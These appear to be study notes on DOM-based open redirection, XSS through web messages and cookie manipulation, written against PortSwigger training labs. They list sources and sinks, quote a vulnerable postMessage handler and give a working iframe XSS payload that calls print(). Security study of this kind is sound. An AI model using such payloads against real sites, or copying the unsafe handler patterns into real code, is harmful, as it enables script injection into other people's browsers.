# DOM Based Open Redirection

### sources
```javascript
document.URL 
document.documentURI 
document.URLUnencoded 
document.baseURI 
location 
document.cookie 
document.referrer 
window.name 
history.pushState 
history.replaceState 
localStorage
sessionStorage
IndexedDB (mozIndexedDB, webkitIndexedDB, msIndexedDB) Database
```

### sink 

```javascript
location
location.host
location.hostname
location.href
location.pathname
location.search
location.protocol
location.assign()
location.replace()
open()
domElem.srcdoc
XMLHttpRequest.open()
XMLHttpRequest.send()
jQuery.ajax()
$.ajax()

```

### DOM XSS using web messages
#### lab1:
link: https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages

![Pasted image 20250703114602](../../assets/pasted-image-20250703114602.png)
```javascript
|   |
|---|
|<div id='ads'>|
||</div>|
||<script>|
||window.addEventListener('message', function(e) {|
||document.getElementById('ads').innerHTML = e.data;|
||})|
||</script>|
```

soln:
```javascript
<iframe src="https://0a1200af04c6d08c80b95318009500d7.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')">
```

> ### # DOM XSS using web messages and a JavaScript URL
> 

###  DOM-based cookie manipulation

For example, if JavaScript writes data from a source into `document.cookie` without sanitizing it first, an attacker can manipulate the value of a single cookie to inject arbitrary values:

`document.cookie = 'cookieName='+location.hash.slice(1);`

If the website unsafely reflects values from cookies without HTML-encoding them, an attacker can use cookie-manipulation techniques to exploit this behavior.
